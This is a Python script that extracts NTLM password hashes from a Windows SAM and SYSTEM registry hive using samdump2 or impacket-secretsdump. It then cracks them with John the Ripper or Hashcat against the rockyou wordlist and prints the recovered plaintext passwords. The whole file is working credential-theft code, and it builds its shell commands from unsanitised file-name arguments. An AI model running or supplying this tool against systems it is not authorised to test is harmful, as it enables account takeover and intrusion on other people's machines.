#!/usr/bin/env python3
import subprocess
import os
import sys
import tempfile

class SAMCracker:
    def __init__(self):
        self.temp_dir = tempfile.mkdtemp()
    
    def extract_hashes(self, sam_file, system_file):
        """Extract hashes from SAM and SYSTEM files"""
        print(f"[*] Extracting hashes from SAM database...")
        
        # Use samdump2 or secretsdump.py
        if os.path.exists("/usr/bin/samdump2"):
            cmd = f"samdump2 {system_file} {sam_file} > {self.temp_dir}/hashes.txt"
        else:
            cmd = f"impacket-secretsdump -sam {sam_file} -system {system_file} LOCAL > {self.temp_dir}/hashes.txt"
        
        subprocess.run(cmd, shell=True)
        
        with open(f"{self.temp_dir}/hashes.txt", "r") as f:
            return f.read()
    
    def crack_with_john(self, hash_file, wordlist="/usr/share/wordlists/rockyou.txt"):
        """Crack hashes using John the Ripper"""
        print(f"[*] Cracking hashes with John the Ripper...")
        
        # First, format the hashes for John
        john_input = f"{self.temp_dir}/john_input.txt"
        
        with open(hash_file, "r") as f:
            content = f.read()
        
        # Extract NTLM hashes (format: user:id:lmhash:nthash:...)
        nt_hashes = []
        for line in content.split('\n'):
            if ':' in line and len(line.split(':')) >= 4:
                parts = line.split(':')
                if len(parts[3]) == 32:  # NTLM hash is 32 chars
                    nt_hashes.append(f"{parts[0]}:{parts[3]}")
        
        with open(john_input, "w") as f:
            f.write('\n'.join(nt_hashes))
        
        # Run John
        cmd = f"john --wordlist={wordlist} --format=nt {john_input}"
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        
        # Show results
        cmd_show = f"john --show {john_input}"
        result_show = subprocess.run(cmd_show, shell=True, capture_output=True, text=True)
        
        cracked = {}
        for line in result_show.stdout.split('\n'):
            if ':' in line:
                user_hash, password = line.split(':', 1)
                user = user_hash.split(':')[0]
                cracked[user] = password
        
        return cracked
    
    def crack_with_hashcat(self, hash_file, wordlist="/usr/share/wordlists/rockyou.txt"):
        """Crack hashes using Hashcat (GPU accelerated)"""
        print(f"[*] Cracking with Hashcat (GPU)...")
        
        cmd = f"hashcat -m 1000 {hash_file} {wordlist} -O -w 3"
        subprocess.run(cmd, shell=True)
        
        cmd_show = f"hashcat -m 1000 {hash_file} --show"
        result = subprocess.run(cmd_show, shell=True, capture_output=True, text=True)
        
        return result.stdout
    
    def cleanup(self):
        """Remove temporary files"""
        import shutil
        shutil.rmtree(self.temp_dir)

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python sam_database_cracker.py <SAM_FILE> <SYSTEM_FILE> [WORDLIST]")
        sys.exit(1)
    
    sam_file = sys.argv[1]
    system_file = sys.argv[2]
    wordlist = sys.argv[3] if len(sys.argv) > 3 else "/usr/share/wordlists/rockyou.txt"
    
    cracker = SAMCracker()
    
    try:
        # Extract hashes
        hashes = cracker.extract_hashes(sam_file, system_file)
        hash_file = f"{cracker.temp_dir}/hashes.txt"
        
        with open(hash_file, "w") as f:
            f.write(hashes)
        
        # Try John first
        john_results = cracker.crack_with_john(hash_file, wordlist)
        
        if john_results:
            print("[+] Cracked passwords with John:")
            for user, password in john_results.items():
                print(f"   {user}:{password}")
        else:
            print("[-] No passwords cracked with John, trying Hashcat...")
            hashcat_results = cracker.crack_with_hashcat(hash_file, wordlist)
            print(hashcat_results)
    
    finally:
        cracker.cleanup()
